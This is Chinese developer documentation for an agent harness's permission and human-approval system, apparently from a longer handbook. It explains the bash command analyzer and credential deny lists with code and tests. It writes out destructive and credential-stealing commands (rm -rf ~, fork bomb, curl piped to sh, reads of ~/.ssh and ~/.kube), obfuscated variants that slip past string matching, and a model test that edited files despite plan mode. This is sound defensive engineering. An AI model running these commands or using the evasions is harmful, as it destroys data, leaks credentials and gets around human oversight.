# 17 权限与人审

一个能读写文件、执行命令的 Agent，每次工具调用前都要回答一个问题：**这一步可以直接做、需要问人，还是不能做？**
本章拆解 flywhl-harness 的判定管线：模式、规则、命令分析、污点如何叠加，人审如何做到“持久等待、只决定一次、审批的就是要执行的动作”，
以及这套机制的边界在哪里。

## 纵深防御：权限只是其中一层

先建立一个预期：任何单层机制都会被绕过。权限系统的定位是 **让大多数调用得到正确的默认处理**，而不是做最终的安全边界。

| 层 | 回答的问题 | 本项目的位置 | 失效时谁兜底 |
|---|---|---|---|
| 模式 | 这个会话整体有多信任 Agent | `Mode`（default / accept_edits / plan / bypass） | 规则 |
| 规则 | 哪些动作被显式放行 / 禁止 | `Rule`、`MANAGED_BASELINE` | 命令分析、人审 |
| 命令分析 | 这条 bash 实际做了什么 | `policy/bash_analyzer.py::analyze` | 人审、沙箱 |
| 污点 | 当前上下文是否可能已被注入，来源见 [19 章](/governance/security#污点-来源声明与默认值) | `RunContext.tainted` | 人审 |
| hooks | 团队自定义的额外约束 | [16 Hooks](/governance/hooks)（只能收紧） | 沙箱 |
| 人审 | 人是否认可这个具体动作 | `ApprovalBroker` | 沙箱、快照回滚 |
| 沙箱 | 即使以上全部失效，损失能有多大（要离开沙箱是一道单独的人工门，规则和模式都放行不了，见 [18 章](/governance/workspace-sandbox#离开沙箱)） | [18 Workspace 与沙箱](/governance/workspace-sandbox) | 审计与恢复 |
| 审计 | 事后能否还原发生了什么 | 事件流、`approvals` 表、轨迹 | — |

## 判定流程

`PermissionPolicy.evaluate()`（`src/flywhl_harness/policy/permissions.py`）与执行器 `ToolExecutor._run_one()` 合起来的流程：

```mermaid
flowchart TD
    A["工具调用 + 已校验参数"] --> B["计算目标串与副作用等级<br/>bash：命令分析决定 effect"]
    B --> CAT{"命令分析标记 catastrophic<br/>或 credential？"}
    CAT -->|"是"| R0["deny：灾难性命令 / 凭证位置<br/>任何模式、规则、授权都不能放行"]
    CAT -->|"否"| C{"规则：deny → ask → allow<br/>先命中者生效"}
    C -->|"命中"| E["规则决定"]
    C -->|"未命中"| D["模式默认姿态"]
    D --> F
    E --> F{"只升不降修正"}
    F -->|"dangerous 且 allow（非 bypass）"| F1["升为 ask"]
    F -->|"污点 且 非只读 且 allow（非 bypass）"| F2["升为 ask"]
    F -->|"否则"| G
    F1 --> G
    F2 --> G
    G["PreToolUse hooks<br/>改写则重新校验 + 重新判定<br/>决策取最严"] --> H{"最终决定"}
    H -->|"deny"| R1["is_error 结果：权限拒绝"]
    H -->|"allow"| X["快照 → 预写 intent → 执行"]
    H -->|"ask"| AP["生成变更预览 + 创建审批对象<br/>Run → waiting_human"]
    AP -->|"批准（可改参数）"| RV["改参：重新校验 + 重新判定<br/>+ 再跑 PreToolUse hooks"] --> X
    AP -->|"拒绝 / 超时 / 取消"| R2["is_error 结果：用户拒绝"]
```

## 四种模式

模式决定 **没有规则命中时** 的默认姿态（`PermissionPolicy._mode_default`）：

| 调用类别 | default | accept_edits | plan | bypass |
|---|---|---|---|---|
| 工作区内只读（read / ls / grep / 只读 bash） | allow | allow | allow | allow |
| 文件工具读取工作区外路径 | ask | ask | deny | allow |
| write / edit 工作区内文件 | ask | **allow** | deny | allow |
| bash 写操作（如 `pytest`、`echo > f`） | ask | ask | deny | allow |
| bash 访问工作区外路径（即使命令只读，如 `cat ~/.bashrc`） | ask | ask | deny | allow |
| 外部副作用（网络、通知、`git push`） | ask | ask | deny | allow |
| dangerous 命令被规则 allow 时 | 升为 ask | 升为 ask | — | 不升级 |
| 污点状态下的非只读 allow | 升为 ask | 升为 ask | — | 不升级 |
| 灾难性命令（`rm -rf ~`、`mkfs`、写块设备……） | deny | deny | deny | **deny** |
| bash 碰到凭证位置（`cat ~/.kube/config`、`tar czf k.tgz ~/.ssh`、`cat $KUBECONFIG`） | deny | deny | deny | **deny** |
| bash 碰到密钥线索（`cat .env`、`pytest tests/test_credentials.py`） | ask | ask | deny | allow |

`examples/05_hooks_permissions.py` 打印的判定矩阵可以直接对照（`read ~/.ssh/id_rsa` 在四种模式下都是 deny，因为托管基线规则先于模式生效）。

几个值得注意的细节：

- **plan 模式是 mask 而不是 remove。** 写工具的定义仍然发给模型，只是在执行层拒绝，拒绝原因里写明“请先给出计划，待用户切换到执行模式后再修改”。
  不删工具定义有两个好处：工具列表是请求前缀的一部分，切换模式不会打破前缀缓存（见 [07 上下文工程](/core/context-engineering)）；
  模型知道有哪些能力，计划里能写出可执行的步骤。
- **plan 模式对副作用是硬上限，规则只能收紧。** 规则先于模式评估，早期版本里规则一命中就不再看模式：用户的 `allow:bash(npm test*)`、
  “本会话总是允许”的授权会在 plan 模式下直接放行写操作；托管基线的 `ask:bash(*.flywhl*)` 会把
  `find . -not -path './.flywhl/*' -exec sed -i …` 变成审批，无人值守自动批准时就在规划阶段改了文件（真实模型测试里出现过）。
  现在 plan 模式下非只读操作一律 deny；只读操作仍按规则判定（命中 ask 规则照样要确认）。
- **bypass 仍然受 deny 规则、灾难性命令和凭证位置拦截约束**，但不再做 dangerous 和污点升级——它只应在隔离沙箱里使用。
- **模式按 Run 生效。** `Harness.set_mode()` 只更新会话元数据，策略对象在 `_build_rc` 构造 Run 时创建，所以运行中切换模式从下一次 Run 起生效。

还有第五种模式 `autonomous`（全自主）。它不改默认姿态：按 default 判定，只是判成 ask 的调用不再等人，按系统沙箱能否兜住当场放行或拒绝。只在系统沙箱实际生效时可用，见下文[全自主模式](#全自主模式)。

与 Claude Code 的模式对照（按调研资料，以官方文档为准）：

| Claude Code | 本项目 | 说明 |
|---|---|---|
| default | default | 基本一致 |
| acceptEdits | accept_edits | 自动接受文件编辑 |
| plan | plan | 只读 |
| bypassPermissions（`--dangerously-skip-permissions`） | bypass / autonomous | bypass 全放行；autonomous 不问人，但要求系统沙箱生效，沙箱兜不住的拒绝 |
| dontAsk | 近似 `on_ask="deny"` | 未预先放行的一律拒绝，见下文“无人值守” |
| auto | 无 | 由后台分类器审查动作，本项目未实现 |

## 规则：语法、优先级与托管基线

规则语法是 `决策:工具(模式)`，工具和模式都是 glob：

```python
_RULE_RE = re.compile(r"^\s*(allow|ask|deny)\s*:\s*([\w*?\-\[\]]+)\s*(?:\((.*)\))?\s*$")
# allow:bash(git status*)    ask:write(src/**)    deny:read(**/.ssh/**)    deny:send_notification
```

规则匹配的不是单个字符串，而是一组“目标串”（`PermissionPolicy._targets`），任一命中即算命中：

| 工具 | 目标串 | 为什么 |
|---|---|---|
| bash | 原命令 + 各段命令 | `deny:bash(rm -rf*)` 要能命中 `ls && rm -rf x` 的第二段 |
| read / write / edit / ls / grep | 原始路径、解析后的绝对路径、相对工作区路径 | `deny:read(*/.ssh/*)` 要同时命中 `~/.ssh/id_rsa` 和 `../../.ssh/id_rsa` |
| 其它 | 参数里 `path` / `command` / `url` / `to` 的第一个 | 例如 `send_notification` 的收件人 |

`fnmatch` 的 `*` 会跨越 `/`，所以 `src/**` 与 `src/*` 等价——写规则时不要指望 `*` 只匹配一层目录。

放行一侧（allow 规则、会话授权、`auto_approve`）对文件工具只认文件实际落在哪里：解析后的绝对路径和相对工作区路径。
原始路径只有在不含 `..`、也没经过工作区里的软链接时才参与匹配。否则 `src/../../etc/hosts`、指向工作区外的 `src/link/hosts`
原样都能被 `allow:read(src/**)` 匹配上，读到的却是工作区外的文件。工作区之外的软链接（macOS 的 `/tmp`）不是仓库能放进来的，
`allow:read(/tmp/**)` 照常命中。deny / ask 是收紧方向，仍然三个目标串都匹配，宁可多命中。

**优先级：deny → ask → allow，先命中者生效。** 规则按来源分为 managed / project / user / session，但来源不参与排序：
任何来源的 deny 都排在所有 allow 之前评估，所以用户规则里的 `allow:bash` 推翻不了托管基线的 deny。
`tests/test_policy.py::test_rule_priority_deny_over_allow` 用 `["allow:bash", "deny:bash(rm -rf*)"]` 验证了这一点：
即便在 bypass 模式下，`rm -rf build` 仍是 deny，`ls` 是 allow。

托管基线 `MANAGED_BASELINE` 默认注入每个策略：

| 规则 | 意图 |
|---|---|
| `deny:read/grep/write/edit(<凭证位置>)`：`.ssh`、`id_rsa`/`id_ed25519`、`.aws`、`.config/gcloud`、`.azure`、`.kube`、`.docker/config.json`、`.netrc`、`.git-credentials`、`.config/gh`、`.pypirc`、`.pgpass`、`.vault-token`、`.gnupg`、`/etc/shadow`、`/proc/*/environ`，以及其它发包与对象存储令牌、钥匙串目录、Web 控制台令牌 `.flywhl/server_token` 等 | 模型不能通过文件工具读写凭证。清单在 `policy/sensitive.py`，与 bash 命令分析的 `CREDENTIAL_HINTS` 共用并由测试逐项核对，bash 命中同样拒绝（见下文“bash 与凭证位置”）；grep 递归遍历时也逐个文件跳过这些位置 |
| `ask:read/grep/write/edit(*.env、.env.*、.npmrc、*_history)` | 常含密钥、也常有正当用途的文件，读写都需确认 |
| `ask:write/edit(.git、.git/*)` | `.git/` 里的 config 与 hooks 会被之后的 git 命令执行（`core.fsmonitor`、pre-commit……），`accept_edits` 也不自动放行 |
| `deny:write/edit(.flywhl/*)`、`ask:write/edit(flywhl.toml)`、`ask:bash(*.flywhl*)` | Agent 不能改写 harness 自己的状态与配置：`.flywhl/` 里是会话库、审批记录、快照与 `.flywhl/config.toml`，`flywhl.toml` 在下次启动时被加载（可以定义命令 hook）。放任它们被改写，等于让 Agent 跨重启给自己提权——`accept_edits` 模式会自动接受工作区内的编辑，bypass 更不必说，所以放在基线里 |
| `deny:bash(rm -rf /)`、`deny:bash(rm -rf /*)`、`deny:bash(rm -rf ~*)`、`deny:bash(mkfs*)`、`deny:bash(:(){*)` | 最具破坏性的命令直接拒绝 |

基线的 bash 规则是 **字符串 glob**，只拦得住字面写法：`rm -fr /`、`rm -r -f /`、`env rm -rf ~`、`timeout 5 rm -rf /`
都不命中 `deny:bash(rm -rf /)`。早期版本里它们在 default 模式下靠命令分析走到 ask，在 bypass 模式下 **直接放行**。
现在识别语义的是命令分析器的 `catastrophic` 标记，`evaluate()` 在查规则之前就处理它：

```python
if analysis and analysis.catastrophic:
    return PermissionResult(Decision.DENY, "灾难性命令，任何模式下都拒绝：" + analysis.catastrophic_reason,
                            "critical", effect, None, analysis.reasons)
all_rules = [*self.rules, *grants]
```

位置决定了语义：它在规则循环、模式默认、会话授权之前返回，所以 bypass 模式、`allow:bash` 规则、“本会话总是允许”都放不过它。
这类命令没有“确认后执行”的合理场景——删家目录、格式化磁盘，人在疲劳时点一次“批准”的代价无法挽回，所以不进审批，直接拒绝。
`tests/test_security.py::test_catastrophic_is_denied_in_every_mode` 在 default / accept_edits / bypass 三种模式下、
带 `allow:bash` 规则，断言 `timeout 5 rm -rf ~` 都是 deny。两层的覆盖面并不重合，可以对照看：

| 命令 | `catastrophic` | 基线 glob | 四种模式下的结果 |
|---|---|---|---|
| `rm -fr /`、`env rm -rf ~`、`rm -rf /usr`、`rm -fr ~/projects` | 是 | 不命中 | 全部 deny（灾难性命令） |
| `rm -rf ~/projects` | 是 | 命中 `deny:bash(rm -rf ~*)` | 全部 deny |
| `rm -rf ~/.cache/pip` | 否（只是 dangerous） | 命中 `deny:bash(rm -rf ~*)` | 全部 deny（托管规则） |
| `rm -fr ~/.cache/pip` | 否 | 不命中 | default / accept_edits 为 ask，plan 为 deny，**bypass 放行** |

`catastrophic` 覆盖“根目录、家目录，以及它们下面的一级目录”（`/usr`、`/etc`、`~/projects`、`$HOME/Documents`）这类整体性破坏。家目录也认字面写法：`/Users/<名字>`、`/home/<名字>`、`/root` 与当前账户的真实家目录（模型常从 `pwd` 的输出里抄来绝对路径）；
更深的路径（清理某个缓存目录）是合理操作，留给审批或沙箱。拒绝理由取的是 **触发灾难判定的那条原因**（`catastrophic_reason`），
而不是排在最前面的原因：`sudo env FOO=1 nice -n 5 rm -rf ~` 显示的是“递归删除 ~”，而不是“sudo 提权执行”
（`tests/test_security.py::test_catastrophic_reason_names_the_real_danger`）。
`dd of=/dev/null`、`echo > /dev/tty` 这类写设备文件只是 dangerous，只有块设备（`/dev/sd*`、`/dev/disk*`、`/dev/nvme*`……）才是灾难。

## bash 与凭证位置

文件工具对凭证位置的拒绝是精确的：目标就是一个路径，解析符号链接后用 glob 比较。bash 只能在命令串里找字样，
早期版本命中后只升为 dangerous：default 模式下要确认，bypass 模式下 `cat ~/.kube/config` 直接执行。补这个口子有三个候选：

| 方案 | bypass | default / accept_edits | `--yes` 自动批准 | 误报的代价 |
|---|---|---|---|---|
| 维持高危要确认 | 放行 | ask | 放行 | 一次审批 |
| 只在 bypass 下拒绝 | deny | ask | **放行** | bypass 下失败一次；有人时一次审批 |
| **任何模式都拒绝（采用）** | deny | deny | deny | 没有“批准后执行”的出路，只能换做法 |

选第三种的理由：

- **没人看的路径不止 bypass。** `on_ask="allow"`（`flywhl run --yes`）会自动批准所有 ask；有人看时，`cat ~/.kube/config`
  像是在排查 kubectl，很容易被顺手批准。凭证一旦进了上下文，就留在事件流、轨迹和日志里，快照回滚撤不回来。
- **只在 bypass 下拒绝说不通。** 最宽松的模式在这一处比 default 更严，同一条命令在 default 下却能批准执行。
- **同一个位置，五个通道给同一个答案。** `test_credential_paths_agree_across_file_tools_and_bash` 在四种模式下、
  带着 `allow:bash` 规则，逐项核对 read / grep / write / edit / bash 都是 deny。

实现上它和灾难性命令走同一条路：命令分析给出 `credential` 标记，`evaluate()` 在查规则之前返回 deny，
所以 allow 规则、“本会话总是允许”、审批改参都放不过它；关掉托管基线（`PermissionPolicy(baseline=False)`）时一并关掉。

**误报的代价决定了只拒绝哪一档。** 硬拒绝没有出路，所以只有“除了碰凭证几乎不会出现在命令里”的字样进入凭证档
（`policy/sensitive.py::CREDENTIAL_HINTS`），目录按完整的路径段匹配：`~/.ssh`、`~/.ssh/x`、`cd ~ && cat .kube/config` 命中，
`src/ssh_utils.py`、`docs/.ssh_notes` 不命中。仍会误伤的三类命令：

| 误报 | 例子 | 出路 |
|---|---|---|
| 命令里只是提到这些字样 | `grep -rn '\.kube/' src`、`git commit -m "补 .ssh 路径"` | grep 工具只检查搜索的路径、不检查搜索词；提交信息先用 write 写进文件再 `git commit -F` |
| 显式使用凭证 | `ssh -i ~/.ssh/deploy host`、`kubectl --kubeconfig ~/.kube/staging get pods` | 用默认位置、`~/.ssh/config` 里的 Host 别名或预先设好的 `KUBECONFIG`，命令里就不出现路径——`ssh deploy-host`、`kubectl get pods` 不受影响 |
| 管理凭证 | `ssh-keygen -f ~/.ssh/id_ed25519`、`chmod 600 ~/.ssh/config`、`cat ~/.ssh/id_ed25519.pub` | 由用户自己执行 |

拒绝理由里提示了 grep 工具和“交给用户执行”两条出路，模型通常能自己换做法。
线索档（`.env`、`credentials` 字样、`.npmrc`、shell 历史，即 `SECRET_HINTS` 多出来的部分）维持高危要确认、bypass 下不升级：
`cp .env.example .env`、`pytest tests/test_credentials.py` 都会命中，误报率高，内容也常是任务本身要用的项目配置。
`tests/test_security.py::test_bash_credential_deny_stays_narrow` 守住这条边界。

**字符串匹配能看到什么。** 匹配同时作用于原始命令串（`sh -c` 字符串、heredoc 里的也算）和 shell 处理之后的每个词——
shlex 已经去掉引号与反斜杠，花括号再按 bash 的规则展开：

| 写法 | 结果 |
|---|---|
| `cat ~/.kube/config`、`tar czf k.tgz ~/.ssh`、`sh -c 'cat ~/.aws/credentials'` | deny |
| `cat ~/.k''ube/config`、`cat ~/.ku\be/config`、`cat ~/.ku{be,}/config`、`eval "cat ~/.do""cker/config.json"` | deny（去引号、展开之后再匹配） |
| `cat $KUBECONFIG`、`cat $XDG_CONFIG_HOME/gh/hosts.yml` | deny（指向凭证位置的环境变量） |
| `D=$HOME/.ku; cat ${D}be/config` | deny（命令里赋过值的变量按取值展开之后再匹配） |
| `D=$(echo $HOME/.ku); cat ${D}be/config`、`cat ~/.kub?/config`、`cat $(printf '\x7e/.kube/config')` | **认不出是凭证**：第二条按工作区外路径，另两条按命令替换，default 下要确认，bypass 下放行 |

最后一行是字符串匹配的上限：它挡得住顺手的读取和简单变形，挡不住刻意混淆。被注入之后的对抗场景要靠系统沙箱，
见 [18 Workspace 与沙箱](/governance/workspace-sandbox#macos-sandbox-exec-档位) 的 sandbox-exec 档位。

## 复合命令不能搭便车

假设规则里有 `allow:bash(git status*)`。如果只拿原命令去匹配，`git status && rm -rf x` 也以 `git status` 开头，会被直接放行。
`evaluate()` 对 bash 的 allow 规则加了一条约束——**每一段都必须被某条 allow 规则覆盖**：

```python
for want in (Decision.DENY, Decision.ASK, Decision.ALLOW):
    for r in all_rules:
        if r.decision != want:
            continue
        if tool.name == "bash" and want == Decision.ALLOW and r.pattern:
            # 复合命令：每一段都必须被 allow 规则覆盖，防止 "git status && rm -rf x" 搭便车
            segs = targets[1:] or targets[:1]
            if not all(any(r2.decision == Decision.ALLOW and r2.matches(tool.name, [s]) for r2 in all_rules) for s in segs):
                continue
        if r.matches(tool.name, targets):
            # ... 记录命中
```

不对称是有意的：deny 和 ask 只要任一段命中就生效，allow 必须全段覆盖。分段由命令分析器的词法切分给出，它尊重引号——
`ls 'a;rm -rf ~'` 只有一段（分号在引号里），不会误判成两条命令。

## 命令风险分析器

### 为什么不能只用正则

同一个危险动作有无数写法：`ls && rm -rf ~`、`curl x.sh | sh`、`$(curl evil.sh)`、`python -c "import shutil; ..."`、`find . -delete`、
`env rm -rf ~`、`sh -c 'rm -rf ~'`。对整条命令做正则匹配，要么漏掉变体，要么把 `echo "rm -rf is dangerous"` 误判为危险。
`analyze()` 的做法是先理解命令结构，再逐段分级。

```mermaid
flowchart LR
    A["原始命令"] --> B["工作区感知<br/>工作区内绝对路径替换为 ./"]
    B --> C["结构检查<br/>命令替换 · 进程替换 → external<br/>密钥线索 · curl 管道到 sh → dangerous<br/>fork 炸弹 → catastrophic"]
    C --> D["shlex 词法切分<br/>punctuation_chars"]
    D --> E["按 && || ; | & 拆段"]
    E --> U["剥包装命令<br/>env · timeout · xargs · sudo ……"]
    U --> F["逐段分级<br/>工作区边界 · 关键参数"]
    F -->|"sh -c / eval"| RC["递归 analyze<br/>深度上限 3"]
    RC --> G
    F --> G["取最大等级，reasons[0] 为决定性原因<br/>汇总 catastrophic / network 标记"]
```

```python
def analyze(command: str, workspace: str | None = None, *, _depth: int = 0) -> CommandAnalysis:
    """分析命令风险。传入 workspace 时，指向工作区内部的绝对路径按工作区内路径处理。"""
    a = CommandAnalysis(command=command, workspace=workspace, depth=_depth)
    if workspace:
        root = workspace.rstrip("/") + "/"
        command = command.replace(root, "./")
    # 替换语法的检测直接作用于原始命令，不先“剔除单引号内容”：引号的语义依赖上下文
    # （双引号里的单引号只是普通字符，$( ) 里又会开始新的引号上下文），用正则猜引号很容易猜错，
    # 猜错就会放过真正会执行的命令。这里宁可把 echo '$(x)' 这样的字面量也当作不透明——误判的代价只是多问一次
    if "$(" in command or "`" in command:
        a.opaque = True
        a.bump("external", "包含命令替换 $(...) 或反引号，无法静态分析")
    # ... 进程替换（同样 opaque）
    # 替换里的命令同样会执行（即使写在双引号里）：递归分析，灾难性命令藏在 "$(...)" 里也要识别出来
    for inner in _SUBST.findall(command):
        _recurse(next(x for x in inner if x), a, "命令替换")
    # ... 密钥线索、fork 炸弹（catastrophic）、curl | sh
    try:
        lex = shlex.shlex(command, posix=True, punctuation_chars=";&|<>()")
        lex.whitespace_split = True
        tokens = list(lex)
    except ValueError as e:  # 引号不配对、结尾一个反斜杠等
        a.bump("external", f"命令无法解析：{e}")
        a.inline = a.opaque = a.network = True
        return a
    # ... 按分隔符拆段，逐段 _classify
```

几处“为什么这样写”：

- **替换语法在原始命令上检测，不先“剔除单引号”。** 单引号里的 `$(...)` 确实不会展开，早期版本因此先用正则 `'[^']*'` 剔除单引号内容再检测。
  但引号的语义依赖上下文：`git status "it's $(rm -rf ~) '"` 里的两个单引号都在双引号内，只是普通字符，正则却把中间的替换当成单引号内容剔掉了；
  `"$(echo "'"; rm -rf ~; echo "'")"` 里，`$( )` 内部又开始一套新的引号上下文。两种写法都会让 `rm -rf ~` 真正执行而检测不到。
  所以现在不猜：任何位置出现替换语法都算不透明，替换内容也都递归分析。代价是 `echo '$(rm -rf ~)'` 这样无害的字面量会被误拒——
  安全检查宁可失败在“多问一次 / 多拒一次”这一侧（fail-closed）。
- **替换里的命令要递归分析，并标记 `opaque`。** 分段只按 `;`、`&&`、`|` 等分隔符切，`git status "$(rm -rf ~)"` 是 **一段**，
  会整段命中 `allow:bash(git status*)`——包括审批时“本会话总是允许”生成的授权。早期版本因此会直接放行它，bypass 模式下连 `echo "$(rm -rf ~)"` 也放行。
  现在替换内容会递归分析（灾难性命令照样拒绝），而 `opaque` 的命令即使命中 allow 规则也降为 ask：

  ```python
  if analysis and analysis.opaque and decision == Decision.ALLOW and self.mode != Mode.BYPASS:
      # allow 规则（含“本会话总是允许”的授权）按命令前缀匹配：git status "$(rm -rf ~)" 会命中 git status*，
      # 但替换里的命令不受规则约束；仓库配置给 git diff 挂的 textconv 同理——这类命令一律交给人确认
      decision, reason = Decision.ASK, "命令实际执行的程序不在命令文本里（命令替换、进程替换、仓库配置或解析不了的命令），不受 allow 规则约束，需要人工确认"
  ```

  见 `tests/test_security.py::test_allow_rule_cannot_cover_command_substitution`、`test_substitution_hiding_catastrophe_is_denied_even_in_bypass`。
- **`punctuation_chars`** 让 `ls&&rm` 这种没有空格的写法也能切出 `&&`。
- **解析失败按 external 处理，并标记 `opaque`。** 引号不配对、结尾一个反斜杠的命令，shell 的理解和我们的理解可能不同（解析器放弃了，bash 照样执行分号后面的命令），
  所以 allow 规则和 `auto_approve` 都覆盖不了它，要人确认；输出按读到外部内容算。
- **工作区感知。** 把工作区根前缀替换成 `./` 之后，`echo hi > /path/to/ws/out.txt` 按工作区内写入（write）处理，
  `echo hi > /etc/out.txt` 仍是工作区外写入（external）——`test_bash_absolute_path_inside_workspace` 覆盖了这对用例。
  替换之后还剩下的绝对路径就都在工作区外，下文的边界检查依赖这一点。
- **`reasons[0]` 是决定性原因。** `bump()` 只在等级提升时把原因插到最前面，审批卡片展示第一条就能回答“为什么要问你”。

### 包装命令：按“真正执行的命令”分类

“命令名 → 等级”的白名单隐含一个假设：命令名决定行为。`env`、`timeout`、`nice`、`xargs`、`sudo` 打破了它——
它们只是“换个方式执行后面那条命令”。早期版本把 `env` 当只读命令，`env rm -rf ~` 因此被判为 read、在 default 模式下直接放行。
`_classify` 现在先调用 `_unwrap`：

```python
def _unwrap(words: list[str], a: CommandAnalysis) -> list[str]:
    """剥掉前置赋值与包装命令，返回真正执行的那条命令（可能为空：例如单独的 ``env``）。"""
    while words:
        while words and _ASSIGN.fullmatch(words[0]):
            words = words[1:]  # FOO=bar cmd ...
        if not words:
            return []
        name = words[0].rsplit("/", 1)[-1]
        if name not in WRAPPERS:
            return words
        rest, takes = words[1:], WRAPPERS[name]
        if name in ("sudo", "doas"):
            a.bump("dangerous", f"{name} 提权执行")
        while rest and (rest[0].startswith("-") or (name == "env" and _ASSIGN.fullmatch(rest[0]))):
            opt = rest.pop(0)
            if name == "env" and opt in ("-S", "--split-string") or opt.startswith("--split-string="):
                a.bump("external", "env -S 会把字符串再切分执行，无法静态分析")
            if opt in takes and rest:
                rest.pop(0)
        # ... command -v 只是查找命令位置，按只读处理；timeout 跳过时长参数
        if not rest:
            return [name] if name == "env" else []  # 单独的 env：打印环境变量
        words = rest
    return words
```

`WRAPPERS` 为每个包装命令记下“带一个参数值的选项”（`nice -n 10`、`timeout -s KILL`、`xargs -I {}`），剥选项时连值一起跳过，
否则 `10` 会被当成命令名、落进“未知命令”。外层是循环，所以 `sudo env FOO=1 nice -n 5 rm -rf ~` 会一层层剥到 `rm`。
覆盖的包装命令：`env`、`nice`、`ionice`、`nohup`、`time`、`timeout`、`command`、`exec`、`stdbuf`、`xargs`、`sudo`、`doas`、`caffeinate`。
`sudo` / `doas` 无论包的是什么都记为 dangerous；单独的 `env` / `printenv` 记为 external（会打印出环境里的密钥），`printenv HOME` 仍是 read。

### sh -c 与 eval：递归分析

`sh -c '...'` 的字符串本身就是一条命令。早期版本对它一律按“内联代码无法静态分析”记为 external，于是 `bash -c 'git status'` 也要问，
而 `sh -c "rm -rf ~"` 只是 ask。现在 `sh` / `bash` / `zsh` / `dash` / `ksh` 的 `-c` 参数和 `eval` 的参数都会被递归分析：

```python
def _recurse(script: str, a: CommandAnalysis, via: str) -> None:
    """``sh -c`` / ``eval`` 的字符串本身就是一条命令：递归分析（限制深度，防止构造的深层嵌套拖慢判定）。"""
    if a.depth >= 3 or not script.strip():
        a.bump("external", f"{via} 嵌套过深或内容为空，无法静态分析")
        return
    inner = analyze(script, a.workspace, _depth=a.depth + 1)
    a.bump(inner.level, f"{via}：{inner.reasons[0] if inner.reasons else '内层命令'}")
    a.reasons.extend(r for r in inner.reasons[1:] if r not in a.reasons)
    a.catastrophic = a.catastrophic or inner.catastrophic
    a.network = a.network or inner.network
```

内层的等级、`catastrophic`、`network` 全部向外传播；超过 3 层或内容为空时回到保守的 external。
从标准输入读脚本（`cat x | bash`）和 `source` 看不到脚本内容，仍按 external 处理。

### 工作区边界：只读命令也可能要问

文件工具早就有“读取工作区外路径需要确认”，bash 通道以前没有：`cat /etc/passwd` 是 read，default 模式直接放行。
读操作没有副作用，但读到的内容会进入模型上下文、轨迹和日志——这相当于一次数据外流的前半段。`_classify` 现在检查每个参数：

```python
# 工作区边界：参数（含 --opt=/path 的值）里出现工作区外路径
for j, w in enumerate(args, start=1):
    if j in redirect_targets:
        continue
    val = w.split("=", 1)[1] if w.startswith("-") and "=" in w else w
    if _is_outside(val, a):
        a.bump("external", f"访问工作区外路径 {val}")
        break
```

`_is_outside` 判定以 `/`、`~`、`$HOME`、`${HOME}` 开头的参数——工作区内的绝对路径在 `analyze()` 开头已被替换成 `./`，剩下的都在外面；
`/dev/null`、`/dev/stdin`、`/dev/urandom` 等少数设备路径豁免。重定向目标另有专门的分支，不在这里重复计算。
结果是 `cat ~/.bashrc`、`ls /usr/local/bin`、`grep -r TODO /` 都成为 external：default / accept_edits 下 ask，plan 下 deny。

### 逐段分级规则

| 等级 | 典型命中 |
|---|---|
| read | `ls`、`cat`、`grep`、`printenv HOME`、`command -v git`、`git status/log/diff`（含 `git -C sub status`）、不带 `-delete/-exec/-fprint` 的 `find`、不含 `w`/`e` 命令的 `sed`、不调用 `system()`/管道/重定向的 `awk`、`bash -c` 里的只读命令 |
| write | `rm`（非根/家目录）、`mkdir`、`pytest`、`make`、`sed -i`、`find -delete/-fprint/-fls`、`sort -o`、`git diff --output=…`、重定向写工作区内文件、`&` 后台执行、**未知命令** |
| external | `curl`、`ssh`、`docker`、`kubectl`、`git push/pull/fetch/clone`、`git config/submodule`、`git -c core.pager=…` / `alias.x=!…`、`npm install`/`pip install`、`python -c`、`cat x \| bash`、`source`、`env -S`、含 `system()` 的 `awk`、含 `w`/`e` 的 `sed`、单独的 `env`/`printenv`、命令替换、**参数或重定向指向工作区外路径** |
| dangerous | `sudo`/`doas`（包着任何命令）、`dd`、`mkfs`、`chown`、`rm -rf ~`、`git push --force`（合写、缩写也算：`-qf`、`--mirror`、`--delete`、`-d`、`--prune`、`:分支`）、`git reset --hard`、`curl \| sh`、密钥线索、写设备文件 |

“未知命令按 write 处理”是关键的保守选择：分析器不认识的东西，至少要在 default 模式下问一次。

`git` 单独解析：先跳过 `-C <dir>`、`--git-dir=…` 等全局选项再取子命令，所以 `git -C sub status` 是 read；
但 `-c` 能配置任意命令（`core.pager`、`core.sshCommand`、`*.textconv`、`alias.x=!cmd`），这类 `-c` 直接记为 external。

密钥线索分两档按字面匹配，都判为 dangerous（见上文“bash 与凭证位置”）。凭证档（`CREDENTIAL_HINTS`）：`.ssh`、`.aws`、`.azure`、
`.kube`、`.gnupg`、`.config/gcloud`、`.config/gh` 这几个目录（按完整路径段），`id_rsa`、`id_ed25519`、`.docker/config.json`、`.netrc`、
`.git-credentials`、`.pypirc`、`.pgpass`、`.vault-token`、`/etc/shadow`、`/proc/*/environ`（与上文托管基线同一份清单），以及 `$KUBECONFIG`、`$GNUPGHOME`、
`$DOCKER_CONFIG`、`$CLOUDSDK_CONFIG`、`$GH_CONFIG_DIR`、`$AWS_SHARED_CREDENTIALS_FILE`、`$XDG_CONFIG_HOME/gh|gcloud`，
和导出 macOS 钥匙串口令的 `security find-generic-password` / `find-internet-password` / `dump-keychain`。
线索档（`SECRET_HINTS` 多出来的部分）：`.env`、`credentials`、`.npmrc`、`*_history`。

### 三个附加标记：catastrophic、credential 与 network

等级回答“要不要问”，三个布尔标记服务于另外几个决策：

| 标记 | 命中条件 | 谁在用 |
|---|---|---|
| `catastrophic` | 递归删除根目录、家目录或根下一级目录（`/usr`、`/etc`……）；`mkfs*`；`dd of=/dev/*`；重定向写块设备（`/dev/sd*`、`/dev/disk*`、`/dev/nvme*`……）；fork 炸弹；`chmod/chown -R` 根或家目录 | `evaluate()` 在一切规则与模式之前直接 deny |
| `credential` | 命令串或 shell 处理后的某个词命中凭证档线索 | 同上，在 catastrophic 之后、规则之前 deny |
| `network` | `curl`/`wget`/`ssh` 等外部命令、`git push/fetch/pull/clone`、`npm install`/`pip install` 等 | `BashTool.untrusted_for()` 据此把输出标记为污点，见下文 |

### 局限：它不是安全边界

模块注释里明确写着：命令分析“仍然不是安全边界——真正的兜底是沙箱”。早期版本可以实测出一批绕过，上面几节逐个补上了：

| 命令 | 早期版本 | 现在（default 模式） |
|---|---|---|
| `env rm -rf ~`、`timeout 5 rm -rf /`、`xargs rm -rf /` | read / write（`env rm -rf ~` 直接 allow） | catastrophic，所有模式 deny |
| `sh -c "rm -rf ~"`、`rm -rf $HOME` | ask | catastrophic，所有模式 deny |
| `awk 'BEGIN{system("rm -rf ~")}'` | read，**allow** | external，ask |
